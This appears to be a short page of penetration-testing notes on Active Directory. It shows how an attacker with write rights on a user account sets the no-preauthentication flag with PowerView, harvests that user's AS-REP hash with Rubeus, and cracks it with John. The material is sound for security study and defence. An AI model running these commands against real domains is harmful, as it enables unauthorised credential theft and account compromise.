---
description: >-
  Active Directory security notes for Enable AS-REP vulnerability via ACL, covering enumeration, Kerberos, credentials, ACL abuse, lateral movement, exploitation workflow, and validation steps.
icon: ticket
layout:
  width: default
  title:
    visible: true
  description:
    visible: false
  tableOfContents:
    visible: true
  outline:
    visible: true
  pagination:
    visible: false
  metadata:
    visible: true
  tags:
    visible: true
  actions:
    visible: true
---

# Enable AS-REP vulnerability via ACL

### Principle

In some cases, a user does not have the `Do not require Kerberos preauthentication` option.

But if we have write rights on this user, for example:

```bash
GenericAll
GenericWrite
WriteAllProperties
```

we can modify its attribute `userAccountControl`.

<figure><img src="../../.gitbook/assets/{FAC8EB71-B662-4726-80F7-FD8BCC583B8E}.png" alt=""><figcaption></figcaption></figure>

### Example with `astrid.niki`

The user `user1` has write permission on:

```bash
astrid.niki
```

We then activate the `DONT_REQ_PREAUTH` option with PowerView:

{% code overflow="wrap" %}
```powershell
Set-DomainObject -Identity astrid.niki -XOR @{useraccountcontrol=4194304}
```
{% endcode %}

<figure><img src="../../.gitbook/assets/{771DF3D4-D4B7-4E41-91EA-1D62ABE0982B}.png" alt=""><figcaption></figcaption></figure>

### Restart AS-REP Roasting

After modification, the user appears in the results:

{% code overflow="wrap" %}
```powershell
.\Rubeus.exe asreproast /format:john /outfile:hash.john
```
{% endcode %}

<figure><img src="../../.gitbook/assets/{712BE102-1190-4BE4-99C1-41C50FD86EBD}.png" alt=""><figcaption></figcaption></figure>

Then we crack the hash:

{% code overflow="wrap" %}
```bash
john hash
```
{% endcode %}

<figure><img src="../../.gitbook/assets/{35435421-ED88-441E-8AAA-A349A919BD98}.png" alt=""><figcaption></figcaption></figure>
